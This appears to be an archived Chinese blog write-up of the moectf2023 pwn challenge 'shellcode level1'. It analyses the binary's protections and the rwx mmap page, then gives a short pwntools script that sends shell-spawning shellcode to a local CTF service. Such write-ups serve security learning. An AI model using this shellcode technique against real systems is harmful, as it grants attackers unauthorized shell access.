---
title: moectf2023 - shellcode level1
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/23/shellcode_level1
published_at: '2023-09-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:cc26b9460d6c124d370b641f290612e9aa6eaa467d57f0630acc06e4f3a5e0ae
---

> **原文标题**：moectf2023 - shellcode level1
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/23/shellcode_level1>
> **发布日期**：2023-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`shellcode_level1`, NX on, PIE on, Canary on, RELRO full
ghidra分析为64位程序

## 解题思路

这次要我们选择内存单元执行，有stack, .bss, heap, mmap页等
其中mmap分配时0页为rw-，后改为rwx；
分配1页时为rwx，后改为---

只要输入4即可执行shellcode，同上题

## EXPLOIT

```iseeu
from pwn import *
sh = remote('localhost', 33251)
sh.sendline(b'4') # mmap paper 0
shc = asm(shellcraft.amd64.sh(), arch='amd64')
sh.sendline(shc)
sh.interactive()
```

Done.
